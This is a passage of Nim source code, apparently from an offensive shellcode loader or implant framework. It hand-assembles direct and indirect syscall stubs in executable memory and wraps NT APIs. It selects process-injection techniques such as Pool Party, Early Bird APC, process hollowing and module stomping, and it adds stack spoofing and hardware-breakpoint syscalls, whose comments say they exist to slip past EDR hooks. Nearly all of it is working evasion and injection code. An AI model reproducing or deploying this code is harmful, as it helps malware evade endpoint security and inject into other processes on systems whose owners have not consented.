      trampoline[38] = 0xFF'u8
      trampoline[39] = 0xD3'u8
      trampoline[40] = 0x48'u8  # sub rsp, 28h
      trampoline[41] = 0x83'u8
      trampoline[42] = 0xEC'u8
      trampoline[43] = 0x28'u8
      trampoline[44] = 0x41'u8  # pop r14
      trampoline[45] = 0x5E'u8
      trampoline[46] = 0x41'u8  # pop r13
      trampoline[47] = 0x5D'u8
      trampoline[48] = 0xC3'u8  # ret
      trampoline[49] = 0x4C'u8  # mov rax, r13
      trampoline[50] = 0x89'u8
      trampoline[51] = 0xE8'u8
      trampoline[52] = 0x49'u8  # mov r10, rcx
      trampoline[53] = 0x89'u8
      trampoline[54] = 0xCA'u8
      trampoline[55] = 0x41'u8  # jmp r14
      trampoline[56] = 0xFF'u8
      trampoline[57] = 0xE6'u8
      trampoline[58] = 0xC3'u8  # ret

      when defined(VERBOSE):
        echo "[+] Allocated Freshy Calls trampoline at ", cast[int](mem).toHex()

      return mem

  proc initSyscalls() =
    when defined(VERBOSE):
      echo "[*] Initializing syscalls..."

    # Build dynamic syscall list based on enabled features
    var syscalls: seq[string] = @[]

    # Memory operations - Worker Factory doesn't need NtProtectVirtualMemory or NtClose
    # Pool Party doesn't need NtAllocateVirtualMemory (uses VirtualAllocEx WinAPI) UNLESS using Caro-XOR2
    # Thread Hijacking doesn't need NtClose (uses CloseHandle WinAPI instead)
    # Module Stomping doesn't need any of these (uses malloc/VirtualProtect/CloseHandle WinAPI)
    # Fibers doesn't need NtClose (uses DeleteFiber and VirtualFree WinAPI)
    # Process Hollowing ALWAYS needs NtAllocateVirtualMemory and NtProtectVirtualMemory
    # Fibers only needs NtProtectVirtualMemory when Caro-Kann is enabled (Plain Fibers allocates RWX directly)
    when not (USE_POOL_PARTY_WAIT or USE_MODULE_STOMPING) or USE_PROCESS_HOLLOWING or (USE_POOL_PARTY_WAIT and USE_CARO_INLINE):
      syscalls.add("NtAllocateVirtualMemory")
    when (not (USE_WORKER_FACTORY or USE_POOL_PARTY_WAIT or USE_MODULE_STOMPING) or USE_PROCESS_HOLLOWING) and (USE_CARO_KANN or not USE_FIBERS):
      syscalls.add("NtProtectVirtualMemory")
    # Plain remote injection doesn't use NtClose (uses CloseHandle WinAPI instead)
    # Process Hollowing still needs NtClose, so we exclude it from this optimization
    when not (USE_WORKER_FACTORY or USE_POOL_PARTY_WAIT or USE_THREAD_HIJACK or USE_MODULE_STOMPING or USE_FIBERS or USE_THREADLESS or ((SPAWN_PROCESS_PATH != "" or INJECT_PROCESS_NAME != "") and not USE_PROCESS_HOLLOWING)):
      syscalls.add("NtClose")

    # Remote injection or process hollowing needs write and thread/context manipulation
    # Pool Party doesn't need NtWriteVirtualMemory (uses WriteProcessMemory WinAPI) UNLESS using Caro-XOR2
    when SPAWN_PROCESS_PATH != "" or INJECT_PROCESS_NAME != "" or USE_PROCESS_HOLLOWING or USE_TRANSACTED_HOLLOWING or USE_RWX_HUNT:
      when defined(VERBOSE):
        echo "[*] Remote injection detected - adding remote syscalls"
      # Pool Party uses WriteProcessMemory WinAPI, not syscall (except Caro-XOR2)
      when not USE_POOL_PARTY_WAIT or USE_CARO_INLINE:
        syscalls.add("NtWriteVirtualMemory")
      when USE_THREAD_HIJACK:
        # WTH doesn't need NtCreateThreadEx - it hijacks existing threads
        when defined(VERBOSE):
          echo "[*] WTH mode - adding thread enumeration syscalls"
        syscalls.add("NtQuerySystemInformation")  # For enumerating threads
        syscalls.add("NtOpenThread")  # For opening thread handle
        syscalls.add("NtGetContextThread")  # For reading thread context (RSP)
        syscalls.add("NtReadVirtualMemory")  # For reading return address from stack
      elif USE_PROCESS_HOLLOWING:
        # Process Hollowing needs PEB access and entry point manipulation
        when defined(VERBOSE):
          echo "[*] Process Hollowing mode - adding hollowing syscalls"
        syscalls.add("NtQueryInformationProcess")  # For getting PEB address
        syscalls.add("NtReadVirtualMemory")  # For reading PEB + PE headers
        syscalls.add("NtResumeThread")  # For resuming hollowed process
      elif USE_EARLY_CASCADE:
        # Early Cascade needs NtResumeThread to resume suspended child process
        when defined(VERBOSE):
          echo "[*] Early Cascade mode - adding resume syscall"
        syscalls.add("NtResumeThread")  # For resuming suspended child process
      elif USE_TRANSACTED_HOLLOWING:
        # Transacted Hollowing needs section mapping + PEB parsing + jump stub
        when defined(VERBOSE):
          echo "[*] Transacted Hollowing mode - adding section mapping + hollowing syscalls"
        syscalls.add("NtCreateSection")           # Create section from transacted file
        syscalls.add("NtMapViewOfSection")        # Map section locally to read shellcode
        syscalls.add("NtUnmapViewOfSection")      # Unmap local view after copy
        syscalls.add("NtQueryInformationProcess") # Get PEB address
        syscalls.add("NtReadVirtualMemory")       # Read PEB + PE headers
        syscalls.add("NtWriteVirtualMemory")      # Write shellcode + 12-byte jump stub
        syscalls.add("NtProtectVirtualMemory")    # Shellcode RX + entry point RW/RX
        syscalls.add("NtResumeThread")            # Resume suspended process
      elif USE_THREAD_NAME_CALLING:
        # Thread Name-Calling: NtSetInformationThread writes shellcode as thread name,
        # GetThreadDescription APC copies to remote heap, RtlDispatchAPC executes.
        # NtQueueApcThreadEx2 is resolved dynamically (7 params, not in syscall dispatch).
        when defined(VERBOSE):
          echo "[*] Thread Name-Calling mode - adding thread naming syscalls"
        syscalls.add("NtSetInformationThread")    # Write shellcode as thread name (kernel pool)
        syscalls.add("NtProtectVirtualMemory")    # Change heap buffer RW → RX
        syscalls.add("NtResumeThread")            # Resume suspended thread
      elif USE_EARLY_BIRD:
        # Early Bird: queue APC on suspended main thread, resume to fire APC
        # before EDR DLLs finish hooking during LdrpInitialize.
        when defined(VERBOSE):
          echo "[*] Early Bird APC mode - adding APC queue + resume syscalls"
        syscalls.add("NtQueueApcThread")          # Queue user APC on suspended thread
        syscalls.add("NtResumeThread")            # Resume suspended thread (APC fires on NtTestAlert)
      elif not (USE_WORKER_FACTORY or USE_POOL_PARTY_WAIT or USE_THREADLESS):
        # Only techniques that actually create remote threads need this
        # Worker Factory and Pool Party hijack existing thread pools
        # Threadless hooks exports and uses existing threads
        syscalls.add("NtCreateThreadEx")  # For remote thread creation
      when INJECT_PROCESS_NAME != "":
        syscalls.add("NtOpenProcess")  # For finding and opening target process
      when USE_RWX_HUNT:
        # RWX hunting needs memory enumeration
        when defined(VERBOSE):
          echo "[*] RWX hunting mode - adding memory query syscalls"
        syscalls.add("NtQueryVirtualMemory")  # For scanning RWX regions
        syscalls.add("NtOpenProcess")  # For opening target process
      when USE_POOL_PARTY_WAIT:
        # Pool Party needs handle enumeration and duplication
        when defined(VERBOSE):
          echo "[*] Pool Party TP_WAIT mode - adding handle hijacking syscalls"
        syscalls.add("NtQueryInformationProcess")  # For getting process handles
        syscalls.add("NtQueryObject")  # For getting object type info
        syscalls.add("NtDuplicateObject")  # For duplicating IoCompletion handle
        syscalls.add("NtAssociateWaitCompletionPacket")  # Undocumented - associate TP_WAIT with IoCompletion port

        # Pool Party + Caro-XOR2 needs memory protection for stub
        when USE_CARO_INLINE:
          syscalls.add("NtProtectVirtualMemory")  # Change stub protection RX->RW->RX
      when USE_WORKER_FACTORY:
        # Worker Factory needs handle enumeration and WF management
        when defined(VERBOSE):
          echo "[*] Worker Factory mode - adding WF syscalls"
        syscalls.add("NtQueryInformationProcess")  # For getting process handles
        syscalls.add("NtQueryObject")  # For handle type identification
        syscalls.add("NtQueryInformationWorkerFactory")  # Query WorkerFactory info
        # NOTE: NtSetInformationWorkerFactory removed - never used in any WF implementation

        # Worker Factory + Caro-XOR2 needs memory protection for stub
        when USE_CARO_INLINE:
          syscalls.add("NtProtectVirtualMemory")  # Change stub protection RX->RW->RX
    else:
      # Local execution
      when USE_MODULE_STOMPING:
        # Module Stomping needs section mapping syscalls
        when defined(VERBOSE):
          echo "[*] Module Stomping mode - adding section mapping syscalls"
        syscalls.add("NtCreateSection")  # For creating section from DLL file
        syscalls.add("NtMapViewOfSection")  # For mapping DLL into current process

        # Caro-Kann needs to allocate RW memory for encrypted shellcode
        when USE_CARO_KANN:
          syscalls.add("NtAllocateVirtualMemory")

        # Caro-Kann XOR2 needs to allocate RW memory and change protections
        when USE_CARO_INLINE:
          syscalls.add("NtAllocateVirtualMemory")
          syscalls.add("NtProtectVirtualMemory")

        # Only add NtCreateThreadEx if NOT using callbacks or Fibers
        # Fibers uses SwitchToFiber() instead of CreateThreadEx
        when not (USE_ENUM_MONITORS or USE_ENUM_FONTS or USE_ENUM_LOCALES or USE_FIBERS or USE_FIBERS_MANUAL):
          syscalls.add("NtCreateThreadEx")  # For creating thread at stomped entry point
      elif not (USE_ENUM_MONITORS or USE_ENUM_FONTS or USE_ENUM_LOCALES or USE_FIBERS or USE_FIBERS_MANUAL):
        # Traditional thread-based execution needs thread/APC syscalls
        # Fibers doesn't need NtQueueApcThread (uses ConvertThreadToFiber/CreateFiber/SwitchToFiber)
        # Manual Fibers doesn't need NtQueueApcThread (pure assembly stack pivot)
        when defined(VERBOSE):
          echo "[*] Local thread-based execution - adding NtQueueApcThread"
        syscalls.add("NtQueueApcThread")  # For APC-based local execution
      else:
        # Callback-based or Fibers execution - no thread syscalls needed!
        when defined(VERBOSE):
          when USE_FIBERS or USE_FIBERS_MANUAL:
            echo "[*] Fibers execution - skipping thread syscalls"
          else:
            echo "[*] Callback-based execution - skipping thread syscalls"

        # Caro-Kann XOR2 with Fibers or Callbacks needs memory syscalls
        when USE_CARO_INLINE and (USE_FIBERS or USE_FIBERS_MANUAL or USE_ENUM_MONITORS or USE_ENUM_FONTS or USE_ENUM_LOCALES):
          syscalls.add("NtProtectVirtualMemory")

    for name in syscalls:
      let info = findSyscallNumber(name)
      if info.ssn != 0 and info.address != nil:
        syscallTable[name] = info
        when defined(VERBOSE):
          echo "[+] ", name, " - SSN: ", info.ssn.toHex(), " Addr: ", cast[int](info.address).toHex()
      else:
        when defined(VERBOSE):
          echo "[-] Failed to find ", name

    when defined(VERBOSE):
      echo "[+] Initialized ", syscalls.len, " syscalls"

    # Allocate trampoline for indirect syscalls
    when USE_INDIRECT_SYSCALLS:
      trampolineStub = allocateTrampoline()
      if trampolineStub == nil:
        when defined(VERBOSE):
          echo "[!] Failed to initialize trampoline"
      else:
        # Cast trampoline directly to function pointer (THIS is the key!)
        doSyscall = cast[SyscallFunc](trampolineStub)

    # Initialize SilentMoonwalk call stack spoofing
    when USE_STACK_SPOOF:
      when defined(VERBOSE):
        echo "[*] Initializing SilentMoonwalk call stack spoofing..."
      if not initStackMoonwalk():
        when defined(VERBOSE):
          echo "[!] Stack spoofing initialization failed (gadgets not found)"
        # Non-fatal - will fall back to normal syscalls
      else:
        when defined(VERBOSE):
          echo "[+] Stack spoofing initialized successfully"

    # Initialize Hardware Breakpoint syscalls
    when USE_HWBP_SYSCALLS:
      when defined(VERBOSE):
        echo "[*] Initializing hardware breakpoint syscalls..."
      if not initHwbpSyscalls():
        when defined(VERBOSE):
          echo "[!] HWBP syscall init failed"
        quit(1)

  when USE_DIRECT_SYSCALLS:
    # Direct syscalls - unified dynamic stub approach for all parameter counts

    # Shared syscall stubs
    var syscall2Stub: pointer = nil
    var syscall4Stub: pointer = nil
    var syscall5Stub: pointer = nil
    var syscall6Stub: pointer = nil

    type Syscall2Func = proc(arg1, arg2: pointer): NTSTATUS {.stdcall.}
    type Syscall4Func = proc(arg1, arg2, arg3, arg4: pointer): NTSTATUS {.stdcall.}
    type Syscall5Func = proc(arg1, arg2, arg3, arg4, arg5: pointer): NTSTATUS {.stdcall.}
    type Syscall6Func = proc(arg1, arg2, arg3, arg4, arg5, arg6: pointer): NTSTATUS {.stdcall.}

    proc syscall2(ssn: DWORD, arg1, arg2: pointer): NTSTATUS =
      if syscall2Stub == nil:
        syscall2Stub = VirtualAlloc(nil, 16, MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READWRITE)
        if syscall2Stub == nil:
          return 0xC0000001'i32

      var stub = cast[ptr UncheckedArray[byte]](syscall2Stub)
      stub[0] = 0x4C'u8; stub[1] = 0x8B'u8; stub[2] = 0xD1'u8  # mov r10, rcx
      stub[3] = 0xB8'u8  # mov eax, imm32
      stub[4] = byte((ssn shr 0) and 0xFF)
      stub[5] = byte((ssn shr 8) and 0xFF)
      stub[6] = byte((ssn shr 16) and 0xFF)
      stub[7] = byte((ssn shr 24) and 0xFF)
      stub[8] = 0x0F'u8; stub[9] = 0x05'u8  # syscall
      stub[10] = 0xC3'u8  # ret

      let fn = cast[Syscall2Func](syscall2Stub)
      return fn(arg1, arg2)

    proc syscall4(ssn: DWORD, arg1, arg2, arg3, arg4: pointer): NTSTATUS =
      if syscall4Stub == nil:
        syscall4Stub = VirtualAlloc(nil, 16, MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READWRITE)
        if syscall4Stub == nil:
          return 0xC0000001'i32

      var stub = cast[ptr UncheckedArray[byte]](syscall4Stub)
      stub[0] = 0x4C'u8; stub[1] = 0x8B'u8; stub[2] = 0xD1'u8  # mov r10, rcx
      stub[3] = 0xB8'u8  # mov eax, imm32
      stub[4] = byte((ssn shr 0) and 0xFF)
      stub[5] = byte((ssn shr 8) and 0xFF)
      stub[6] = byte((ssn shr 16) and 0xFF)
      stub[7] = byte((ssn shr 24) and 0xFF)
      stub[8] = 0x0F'u8; stub[9] = 0x05'u8  # syscall
      stub[10] = 0xC3'u8  # ret

      let fn = cast[Syscall4Func](syscall4Stub)
      return fn(arg1, arg2, arg3, arg4)

    proc syscall5(ssn: DWORD, arg1, arg2, arg3, arg4, arg5: pointer): NTSTATUS =
      if syscall5Stub == nil:
        syscall5Stub = VirtualAlloc(nil, 16, MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READWRITE)
        if syscall5Stub == nil:
          return 0xC0000001'i32

      var stub = cast[ptr UncheckedArray[byte]](syscall5Stub)
      stub[0] = 0x4C'u8; stub[1] = 0x8B'u8; stub[2] = 0xD1'u8  # mov r10, rcx
      stub[3] = 0xB8'u8  # mov eax, imm32
      stub[4] = byte((ssn shr 0) and 0xFF)
      stub[5] = byte((ssn shr 8) and 0xFF)
      stub[6] = byte((ssn shr 16) and 0xFF)
      stub[7] = byte((ssn shr 24) and 0xFF)
      stub[8] = 0x0F'u8; stub[9] = 0x05'u8  # syscall
      stub[10] = 0xC3'u8  # ret

      let fn = cast[Syscall5Func](syscall5Stub)
      return fn(arg1, arg2, arg3, arg4, arg5)

    proc syscall6(ssn: DWORD, arg1, arg2, arg3, arg4, arg5, arg6: pointer): NTSTATUS =
      if syscall6Stub == nil:
        syscall6Stub = VirtualAlloc(nil, 16, MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READWRITE)
        if syscall6Stub == nil:
          return 0xC0000001'i32

      var stub = cast[ptr UncheckedArray[byte]](syscall6Stub)
      stub[0] = 0x4C'u8; stub[1] = 0x8B'u8; stub[2] = 0xD1'u8  # mov r10, rcx
      stub[3] = 0xB8'u8  # mov eax, imm32
      stub[4] = byte((ssn shr 0) and 0xFF)
      stub[5] = byte((ssn shr 8) and 0xFF)
      stub[6] = byte((ssn shr 16) and 0xFF)
      stub[7] = byte((ssn shr 24) and 0xFF)
      stub[8] = 0x0F'u8; stub[9] = 0x05'u8  # syscall
      stub[10] = 0xC3'u8  # ret

      let fn = cast[Syscall6Func](syscall6Stub)
      return fn(arg1, arg2, arg3, arg4, arg5, arg6)

    # Build a dynamic syscall stub for 7 parameters
    type Syscall7Func = proc(arg1, arg2, arg3, arg4, arg5, arg6, arg7: pointer): NTSTATUS {.stdcall.}

    var syscall7Stub: pointer = nil

    proc syscall7(ssn: DWORD, arg1, arg2, arg3, arg4, arg5, arg6, arg7: pointer): NTSTATUS =
      if syscall7Stub == nil:
        syscall7Stub = VirtualAlloc(nil, 16, MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READWRITE)
        if syscall7Stub == nil:
          return 0xC0000001'i32

      var stub = cast[ptr UncheckedArray[byte]](syscall7Stub)
      stub[0] = 0x4C'u8; stub[1] = 0x8B'u8; stub[2] = 0xD1'u8  # mov r10, rcx
      stub[3] = 0xB8'u8  # mov eax, imm32
      stub[4] = byte((ssn shr 0) and 0xFF)
      stub[5] = byte((ssn shr 8) and 0xFF)
      stub[6] = byte((ssn shr 16) and 0xFF)
      stub[7] = byte((ssn shr 24) and 0xFF)
      stub[8] = 0x0F'u8; stub[9] = 0x05'u8  # syscall
      stub[10] = 0xC3'u8  # ret

      let fn = cast[Syscall7Func](syscall7Stub)
      return fn(arg1, arg2, arg3, arg4, arg5, arg6, arg7)

    # Build a dynamic syscall stub for 8 parameters
    type Syscall8Func = proc(arg1, arg2, arg3, arg4, arg5, arg6, arg7, arg8: pointer): NTSTATUS {.stdcall.}

    var syscall8Stub: pointer = nil

    proc syscall8(ssn: DWORD, arg1, arg2, arg3, arg4, arg5, arg6, arg7, arg8: pointer): NTSTATUS =
      if syscall8Stub == nil:
        syscall8Stub = VirtualAlloc(nil, 16, MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READWRITE)
        if syscall8Stub == nil:
          return 0xC0000001'i32

      var stub = cast[ptr UncheckedArray[byte]](syscall8Stub)
      stub[0] = 0x4C'u8; stub[1] = 0x8B'u8; stub[2] = 0xD1'u8  # mov r10, rcx
      stub[3] = 0xB8'u8  # mov eax, imm32
      stub[4] = byte((ssn shr 0) and 0xFF)
      stub[5] = byte((ssn shr 8) and 0xFF)
      stub[6] = byte((ssn shr 16) and 0xFF)
      stub[7] = byte((ssn shr 24) and 0xFF)
      stub[8] = 0x0F'u8; stub[9] = 0x05'u8  # syscall
      stub[10] = 0xC3'u8  # ret

      let fn = cast[Syscall8Func](syscall8Stub)
      return fn(arg1, arg2, arg3, arg4, arg5, arg6, arg7, arg8)

    # Build a dynamic syscall stub for 10 parameters
    type Syscall10Func = proc(arg1, arg2, arg3, arg4, arg5, arg6, arg7, arg8, arg9, arg10: pointer): NTSTATUS {.stdcall.}

    var syscall10Stub: pointer = nil

    proc syscall10(ssn: DWORD, arg1, arg2, arg3, arg4, arg5, arg6, arg7, arg8, arg9, arg10: pointer): NTSTATUS =
      if syscall10Stub == nil:
        syscall10Stub = VirtualAlloc(nil, 16, MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READWRITE)
        if syscall10Stub == nil:
          return 0xC0000001'i32

      var stub = cast[ptr UncheckedArray[byte]](syscall10Stub)
      stub[0] = 0x4C'u8; stub[1] = 0x8B'u8; stub[2] = 0xD1'u8  # mov r10, rcx
      stub[3] = 0xB8'u8  # mov eax, imm32
      stub[4] = byte((ssn shr 0) and 0xFF)
      stub[5] = byte((ssn shr 8) and 0xFF)
      stub[6] = byte((ssn shr 16) and 0xFF)
      stub[7] = byte((ssn shr 24) and 0xFF)
      stub[8] = 0x0F'u8; stub[9] = 0x05'u8  # syscall
      stub[10] = 0xC3'u8  # ret

      let fn = cast[Syscall10Func](syscall10Stub)
      return fn(arg1, arg2, arg3, arg4, arg5, arg6, arg7, arg8, arg9, arg10)

    # Build a dynamic syscall stub for 11 parameters
    type Syscall11Func = proc(arg1, arg2, arg3, arg4, arg5, arg6, arg7, arg8, arg9, arg10, arg11: pointer): NTSTATUS {.stdcall.}

    var syscall11Stub: pointer = nil

    proc syscall11(ssn: DWORD, arg1, arg2, arg3, arg4, arg5, arg6, arg7, arg8, arg9, arg10, arg11: pointer): NTSTATUS =
      # Allocate stub on first call
      if syscall11Stub == nil:
        syscall11Stub = VirtualAlloc(nil, 16, MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READWRITE)
        if syscall11Stub == nil:
          return 0xC0000001'i32

      # Build syscall stub: mov r10,rcx; mov eax,ssn; syscall; ret
      var stub = cast[ptr UncheckedArray[byte]](syscall11Stub)
      stub[0] = 0x4C'u8  # mov r10, rcx
      stub[1] = 0x8B'u8
      stub[2] = 0xD1'u8
      stub[3] = 0xB8'u8  # mov eax, imm32
      stub[4] = byte((ssn shr 0) and 0xFF)
      stub[5] = byte((ssn shr 8) and 0xFF)
      stub[6] = byte((ssn shr 16) and 0xFF)
      stub[7] = byte((ssn shr 24) and 0xFF)
      stub[8] = 0x0F'u8  # syscall
      stub[9] = 0x05'u8
      stub[10] = 0xC3'u8 # ret

      # Call the stub as a function
      let fn = cast[Syscall11Func](syscall11Stub)
      return fn(arg1, arg2, arg3, arg4, arg5, arg6, arg7, arg8, arg9, arg10, arg11)

  # Wrapper functions - now much simpler!
  proc NtAllocateVirtualMemory(
      ProcessHandle: HANDLE,
      BaseAddress: ptr PVOID,
      ZeroBits: ULONG_PTR,
      RegionSize: ptr SIZE_T,
      AllocationType: ULONG,
      Protect: ULONG
  ): NTSTATUS =
    if not syscallTable.hasKey("NtAllocateVirtualMemory"):
      return 0xC0000001'i32

    let info = syscallTable["NtAllocateVirtualMemory"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall6(info.ssn, hwbpGetFuncAddr("NtAllocateVirtualMemory"),
                       cast[pointer](ProcessHandle),
                       cast[pointer](BaseAddress),
                       cast[pointer](ZeroBits),
                       cast[pointer](RegionSize),
                       cast[pointer](AllocationType),
                       cast[pointer](Protect))
    elif USE_STACK_SPOOF:
      return cast[NTSTATUS](callSpoofed(
        info.ssn,
        info.address,
        cast[uint64](ProcessHandle),
        cast[uint64](BaseAddress),
        cast[uint64](ZeroBits),
        cast[uint64](RegionSize),
        cast[uint64](AllocationType),
        cast[uint64](Protect)
      ))
    elif USE_INDIRECT_SYSCALLS:
      # Pass arguments directly - varargs handles it
      return doSyscall(info.ssn, info.address,
                      ProcessHandle,
                      BaseAddress,
                      ZeroBits,
                      RegionSize,
                      AllocationType,
                      Protect)
    elif USE_DIRECT_SYSCALLS:
      return syscall6(info.ssn,
                     cast[pointer](ProcessHandle),
                     cast[pointer](BaseAddress),
                     cast[pointer](ZeroBits),
                     cast[pointer](RegionSize),
                     cast[pointer](AllocationType),
                     cast[pointer](Protect))
    else:
      # Fallback to Windows API
      let allocAddr = VirtualAlloc(nil, RegionSize[], AllocationType, Protect)
      if allocAddr == nil:
        return 0xC0000017'i32
      BaseAddress[] = allocAddr
      return 0

  proc NtProtectVirtualMemory(
      ProcessHandle: HANDLE,
      BaseAddress: ptr PVOID,
      RegionSize: ptr SIZE_T,
      NewProtect: ULONG,
      OldProtect: ptr ULONG
  ): NTSTATUS =
    if not syscallTable.hasKey("NtProtectVirtualMemory"):
      return 0xC0000001'i32

    let info = syscallTable["NtProtectVirtualMemory"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall5(info.ssn, hwbpGetFuncAddr("NtProtectVirtualMemory"),
                       cast[pointer](ProcessHandle),
                       cast[pointer](BaseAddress),
                       cast[pointer](RegionSize),
                       cast[pointer](NewProtect),
                       cast[pointer](OldProtect))
    elif USE_STACK_SPOOF:
      return cast[NTSTATUS](callSpoofed(
        info.ssn,
        info.address,
        cast[uint64](ProcessHandle),
        cast[uint64](BaseAddress),
        cast[uint64](RegionSize),
        cast[uint64](NewProtect),
        cast[uint64](OldProtect)
      ))
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      ProcessHandle,
                      BaseAddress,
                      RegionSize,
                      NewProtect,
                      OldProtect)
    elif USE_DIRECT_SYSCALLS:
      return syscall5(info.ssn,
                     cast[pointer](ProcessHandle),
                     cast[pointer](BaseAddress),
                     cast[pointer](RegionSize),
                     cast[pointer](NewProtect),
                     cast[pointer](OldProtect))
    else:
      # Fallback to Windows API
      let success = VirtualProtect(BaseAddress[], RegionSize[], NewProtect, OldProtect)
      if success == 0:
        return 0xC0000045'i32
      return 0

  proc NtWriteVirtualMemory(
      ProcessHandle: HANDLE,
      BaseAddress: PVOID,
      Buffer: PVOID,
      NumberOfBytesToWrite: SIZE_T,
      NumberOfBytesWritten: ptr SIZE_T
  ): NTSTATUS =
    if not syscallTable.hasKey("NtWriteVirtualMemory"):
      return 0xC0000001'i32

    let info = syscallTable["NtWriteVirtualMemory"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall5(info.ssn, hwbpGetFuncAddr("NtWriteVirtualMemory"),
                       cast[pointer](ProcessHandle),
                       BaseAddress,
                       Buffer,
                       cast[pointer](NumberOfBytesToWrite),
                       cast[pointer](NumberOfBytesWritten))
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      ProcessHandle,
                      BaseAddress,
                      Buffer,
                      NumberOfBytesToWrite,
                      NumberOfBytesWritten)
    elif USE_DIRECT_SYSCALLS:
      return syscall5(info.ssn,
                     cast[pointer](ProcessHandle),
                     BaseAddress,
                     Buffer,
                     cast[pointer](NumberOfBytesToWrite),
                     cast[pointer](NumberOfBytesWritten))
    else:
      # Fallback to Windows API
      let success = WriteProcessMemory(ProcessHandle, BaseAddress, Buffer, NumberOfBytesToWrite, NumberOfBytesWritten)
      if success == 0:
        return 0xC0000045'i32
      return 0

  proc NtCreateThreadEx(
      ThreadHandle: ptr HANDLE,
      DesiredAccess: ACCESS_MASK,
      ObjectAttributes: PVOID,
      ProcessHandle: HANDLE,
      StartRoutine: PVOID,
      Argument: PVOID,
      CreateFlags: ULONG,
      ZeroBits: SIZE_T,
      StackSize: SIZE_T,
      MaximumStackSize: SIZE_T,
      AttributeList: PVOID
  ): NTSTATUS =
    if not syscallTable.hasKey("NtCreateThreadEx"):
      return 0xC0000001'i32

    let info = syscallTable["NtCreateThreadEx"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall11(info.ssn, hwbpGetFuncAddr("NtCreateThreadEx"),
                        ThreadHandle,
                        cast[pointer](DesiredAccess),
                        ObjectAttributes,
                        cast[pointer](ProcessHandle),
                        StartRoutine,
                        Argument,
                        cast[pointer](CreateFlags),
                        cast[pointer](ZeroBits),
                        cast[pointer](StackSize),
                        cast[pointer](MaximumStackSize),
                        AttributeList)
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      ThreadHandle,
                      DesiredAccess,
                      ObjectAttributes,
                      ProcessHandle,
                      StartRoutine,
                      Argument,
                      CreateFlags,
                      ZeroBits,
                      StackSize,
                      MaximumStackSize,
                      AttributeList)
    elif USE_DIRECT_SYSCALLS:
      return syscall11(info.ssn,
                      ThreadHandle,
                      cast[pointer](DesiredAccess),
                      ObjectAttributes,
                      cast[pointer](ProcessHandle),
                      StartRoutine,
                      Argument,
                      cast[pointer](CreateFlags),
                      cast[pointer](ZeroBits),
                      cast[pointer](StackSize),
                      cast[pointer](MaximumStackSize),
                      AttributeList)
    else:
      # Fallback to Windows API
      let hThread = CreateThread(nil, 0, cast[LPTHREAD_START_ROUTINE](StartRoutine), Argument, 0, nil)
      if hThread == 0:
        return 0xC00000BB'i32
      ThreadHandle[] = hThread
      return 0

  proc NtQueueApcThread(
      ThreadHandle: HANDLE,
      ApcRoutine: PVOID,
      ApcArgument1: PVOID,
      ApcArgument2: PVOID,
      ApcArgument3: PVOID
  ): NTSTATUS =
    if not syscallTable.hasKey("NtQueueApcThread"):
      return 0xC0000001'i32

    let info = syscallTable["NtQueueApcThread"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall5(info.ssn, hwbpGetFuncAddr("NtQueueApcThread"),
                       cast[pointer](ThreadHandle),
                       ApcRoutine,
                       ApcArgument1,
                       ApcArgument2,
                       ApcArgument3)
    elif USE_STACK_SPOOF:
      return cast[NTSTATUS](callSpoofed(
        info.ssn,
        info.address,
        cast[uint64](ThreadHandle),
        cast[uint64](ApcRoutine),
        cast[uint64](ApcArgument1),
        cast[uint64](ApcArgument2),
        cast[uint64](ApcArgument3)
      ))
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      ThreadHandle,
                      ApcRoutine,
                      ApcArgument1,
                      ApcArgument2,
                      ApcArgument3)
    elif USE_DIRECT_SYSCALLS:
      return syscall5(info.ssn,
                     cast[pointer](ThreadHandle),
                     ApcRoutine,
                     ApcArgument1,
                     ApcArgument2,
                     ApcArgument3)
    else:
      # Fallback to Windows API
      return 0xC0000001'i32  # No direct Windows API equivalent

  proc NtSetInformationThread(
      ThreadHandle: HANDLE,
      ThreadInformationClass: ULONG,
      ThreadInformation: PVOID,
      ThreadInformationLength: ULONG
  ): NTSTATUS =
    if not syscallTable.hasKey("NtSetInformationThread"):
      return 0xC0000001'i32

    let info = syscallTable["NtSetInformationThread"]

    when USE_HWBP_SYSCALLS:
      return hwbpCall4(info.ssn, hwbpGetFuncAddr("NtSetInformationThread"),
                       cast[pointer](ThreadHandle),
                       cast[pointer](ThreadInformationClass),
                       ThreadInformation,
                       cast[pointer](ThreadInformationLength))
    elif USE_STACK_SPOOF:
      return cast[NTSTATUS](callSpoofed(
        info.ssn,
        info.address,
        cast[uint64](ThreadHandle),
        cast[uint64](ThreadInformationClass),
        cast[uint64](ThreadInformation),
        cast[uint64](ThreadInformationLength)
      ))
    elif USE_INDIRECT_SYSCALLS:
      return doSyscall(info.ssn, info.address,
                      ThreadHandle,
                      ThreadInformationClass,
                      ThreadInformation,
                      ThreadInformationLength)
    elif USE_DIRECT_SYSCALLS:
      return syscall4(info.ssn,
                     cast[pointer](ThreadHandle),
                     cast[pointer](ThreadInformationClass),
                     ThreadInformation,
                     cast[pointer](ThreadInformationLength))
    else:
      # Fallback: dynamically resolve from ntdll
      type NtSetInformationThreadProc = proc(ThreadHandle: HANDLE, ThreadInformationClass: ULONG, ThreadInformation: PVOID, ThreadInformationLength: ULONG): NTSTATUS {.stdcall.}
      let hNtdll = GetModuleHandleA("ntdll.dll")
      let pFunc = GetProcAddress(hNtdll, "NtSetInformationThread")
      if pFunc == nil:
        return 0xC0000001'i32
      return cast[NtSetInformationThreadProc](pFunc)(ThreadHandle, ThreadInformationClass, ThreadInformation, ThreadInformationLength)

  proc NtQueryInformationThread(
      ThreadHandle: HANDLE,
